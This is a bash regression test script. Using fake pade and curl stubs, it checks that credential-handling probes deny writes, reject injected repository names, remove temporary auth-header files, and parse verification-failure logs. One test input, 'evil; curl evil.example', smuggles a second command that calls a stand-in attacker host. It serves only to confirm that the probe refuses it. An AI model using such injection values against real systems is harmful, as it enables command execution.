#!/usr/bin/env bash
# Credential-free probe regression tests (fake pade/curl; no live broker).
set -euo pipefail

TESTS_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
HARNESS_DIR="$(cd "$TESTS_DIR/.." && pwd)"
PROBES="$HARNESS_DIR/probes"
PASS=0
FAIL=0

pass() { echo "PASS: $1"; PASS=$((PASS + 1)); }
fail() { echo "FAIL: $1" >&2; FAIL=$((FAIL + 1)); }

# --- write_deny: require HTTP 403; reject 401/500/transport/unbound ----------
run_write_deny_with_fake_pade() {
  local scenario="$1"
  local work
  work="$(mktemp -d "${TMPDIR:-/tmp}/exp003-wd.XXXXXX")"
  mkdir -p "$work/bin" "$work/cfg"
  cat >"$work/cfg/session.yaml" <<'EOF'
apiVersion: pade.local/v1alpha1
kind: DevelopmentSession
metadata:
  name: test
spec:
  capabilities:
    github.repo.write:
      access: write
      required: true
EOF
  cat >"$work/cfg/bindings.yaml" <<'EOF'
capabilities:
  github.repo.write:
    provider: broker
EOF

  cat >"$work/bin/pade" <<EOF
#!/usr/bin/env bash
set -euo pipefail
if [[ "\$1" == "--version" ]]; then
  echo "pade version v0.4.2 (test)"
  exit 0
fi
if [[ "\$1" == "validate" ]]; then exit 0; fi
# exec path — emit scenario-specific stderr and exit
scenario="$scenario"
case "\$scenario" in
  deny403)
    echo "broker authorization denied: HTTP 403 Forbidden" >&2
    exit 1
    ;;
  auth401)
    echo "broker returned HTTP 401 unauthorized" >&2
    exit 1
    ;;
  server500)
    echo "broker returned HTTP 500 internal server error" >&2
    exit 1
    ;;
  transport)
    echo "curl: (7) Failed to connect: connection refused" >&2
    exit 1
    ;;
  unbound)
    echo "capability github.repo.write is not bound" >&2
    exit 1
    ;;
  succeed)
    # Run the child (should cause probe failure).
    while [[ \$# -gt 0 ]]; do
      if [[ "\$1" == "--" ]]; then shift; break; fi
      shift
    done
    exec "\$@"
    ;;
esac
EOF
  chmod +x "$work/bin/pade"

  env -i PATH="$work/bin:/usr/bin:/bin" HOME="$work" \
    PADE_SESSION="$work/cfg/session.yaml" \
    PADE_BINDINGS="$work/cfg/bindings.yaml" \
    bash "$PROBES/credential_safe_write_deny.sh"
  local rc=$?
  rm -rf "$work"
  return "$rc"
}

if run_write_deny_with_fake_pade deny403 >/dev/null 2>&1; then
  pass "write_deny accepts explicit HTTP 403"
else
  fail "write_deny accepts explicit HTTP 403"
fi

for bad in auth401 server500 transport unbound succeed; do
  if run_write_deny_with_fake_pade "$bad" >/dev/null 2>&1; then
    fail "write_deny rejects $bad"
  else
    pass "write_deny rejects $bad"
  fi
done

# --- credential_safe_read: malicious TARGET_REPO refused before child -------
work_r="$(mktemp -d "${TMPDIR:-/tmp}/exp003-rd.XXXXXX")"
mkdir -p "$work_r/bin" "$work_r/cfg"
cat >"$work_r/cfg/session.yaml" <<'EOF'
apiVersion: pade.local/v1alpha1
kind: DevelopmentSession
metadata:
  name: test
spec:
  capabilities:
    github.repo.read:
      access: read
      required: true
EOF
cat >"$work_r/cfg/bindings.yaml" <<'EOF'
capabilities:
  github.repo.read:
    provider: broker
EOF
cat >"$work_r/bin/pade" <<'EOF'
#!/usr/bin/env bash
# Should never be reached for malicious TARGET_REPO (parent validates first).
echo "PADE_REACHED" >&2
exit 99
EOF
chmod +x "$work_r/bin/pade"
# Also need pade --version to pass before TARGET_REPO check... actually
# order in probe: validate TARGET_REPO first, then command -v pade, then version.
# Malicious repo should die at syntax check before pade is invoked for exec.
# But --version happens after syntax check. Provide version-capable stub:
cat >"$work_r/bin/pade" <<'EOF'
#!/usr/bin/env bash
if [[ "${1:-}" == "--version" ]]; then echo "pade version v0.4.2 (test)"; exit 0; fi
if [[ "${1:-}" == "validate" ]]; then exit 0; fi
echo "PADE_EXEC_REACHED" >&2
exit 99
EOF
chmod +x "$work_r/bin/pade"

if env -i PATH="$work_r/bin:/usr/bin:/bin" HOME="$work_r" \
  PADE_SESSION="$work_r/cfg/session.yaml" \
  PADE_BINDINGS="$work_r/cfg/bindings.yaml" \
  PADE_CODER_TARGET_REPO='evil; curl evil.example' \
  bash "$PROBES/credential_safe_read.sh" >/dev/null 2>&1; then
  fail "credential_safe_read rejects malicious TARGET_REPO"
else
  pass "credential_safe_read rejects malicious TARGET_REPO"
fi

# Valid syntax but fake curl/token path: ensure argv-safe child gets repo as $1
# and cleans up temp dir on curl failure.
cat >"$work_r/bin/pade" <<'EOF'
#!/usr/bin/env bash
if [[ "${1:-}" == "--version" ]]; then echo "pade version v0.4.2 (test)"; exit 0; fi
if [[ "${1:-}" == "validate" ]]; then exit 0; fi
# Simulate pade exec: export fake token and run child after --
while [[ $# -gt 0 ]]; do
  if [[ "$1" == "--" ]]; then shift; break; fi
  shift
done
export GITHUB_TOKEN="gho_FAKE_TEST_TOKEN_NOT_REAL_000"
exec "$@"
EOF
chmod +x "$work_r/bin/pade"
cat >"$work_r/bin/curl" <<'EOF'
#!/usr/bin/env bash
# Fail after "using" header file — probe must still clean WORKDIR via trap.
echo "curl transport failure" >&2
exit 22
EOF
chmod +x "$work_r/bin/curl"

# Count leftover exp003-cred dirs before/after under work_r tmp
export TMPDIR="$work_r/tmp"
mkdir -p "$TMPDIR"
set +e
env -i PATH="$work_r/bin:/usr/bin:/bin" HOME="$work_r" TMPDIR="$TMPDIR" \
  PADE_SESSION="$work_r/cfg/session.yaml" \
  PADE_BINDINGS="$work_r/cfg/bindings.yaml" \
  PADE_CODER_TARGET_REPO='After-Certainty/after-certainty' \
  bash "$PROBES/credential_safe_read.sh" >/dev/null 2>&1
set -e
leftover="$(find "$TMPDIR" -maxdepth 1 -type d -name 'exp003-cred.*' 2>/dev/null | wc -l | tr -d ' ')"
if [[ "$leftover" == "0" ]]; then
  pass "credential_safe_read cleans temp dir after curl failure"
else
  fail "credential_safe_read cleans temp dir after curl failure (leftover=$leftover)"
fi

# Header files must not linger with bearer content.
if find "$TMPDIR" -type f -name 'auth.hdr' 2>/dev/null | grep -q .; then
  fail "credential_safe_read leaves no auth.hdr after failure"
else
  pass "credential_safe_read leaves no auth.hdr after failure"
fi

rm -rf "$work_r"
unset TMPDIR

# --- verify_failure: generic sync skip alone must not pass ------------------
work_v="$(mktemp -d "${TMPDIR:-/tmp}/exp003-vf.XXXXXX")"
mkdir -p "$work_v/.coder-modules/after-certainty/rc-trusted-bindings/logs"
mkdir -p "$work_v/.config/pade"
# Only generic marker — should FAIL the probe.
cat >"$work_v/.coder-modules/after-certainty/rc-trusted-bindings/logs/run.log" <<'EOF'
INFO sync_complete_skipped_after_failure reason=network
EOF
cat >"$work_v/.config/pade/coder-bindings.yaml" <<'EOF'
capabilities: {}
EOF

if env -i PATH="/usr/bin:/bin" HOME="$work_v" \
  bash "$PROBES/verify_failure.sh" >/dev/null 2>&1; then
  fail "verify_failure rejects generic sync-skip alone"
else
  pass "verify_failure rejects generic sync-skip alone"
fi

# Full crypto diagnostic + empty bindings + no verified artifacts — should pass
# (unbound check needs pade; provide stub that rejects).
cat >"$work_v/.coder-modules/after-certainty/rc-trusted-bindings/logs/run.log" <<'EOF'
STOP: untrusted_handoff verification_failed signature_mismatch
sync_complete_skipped_after_failure
EOF
mkdir -p "$work_v/bin"
cat >"$work_v/bin/pade" <<'EOF'
#!/usr/bin/env bash
if [[ "${1:-}" == "--version" ]]; then echo "pade version v0.4.2 (test)"; exit 0; fi
echo "capability not bound" >&2
exit 1
EOF
chmod +x "$work_v/bin/pade"
# Fresh mtime
touch "$work_v/.coder-modules/after-certainty/rc-trusted-bindings/logs/run.log"

if env -i PATH="$work_v/bin:/usr/bin:/bin" HOME="$work_v" \
  bash "$PROBES/verify_failure.sh" >/dev/null 2>&1; then
  pass "verify_failure accepts untrusted_handoff + sync skip + unbound"
else
  fail "verify_failure accepts untrusted_handoff + sync skip + unbound"
fi

rm -rf "$work_v"

echo
echo "probes: $PASS passed, $FAIL failed"
[[ "$FAIL" -eq 0 ]]
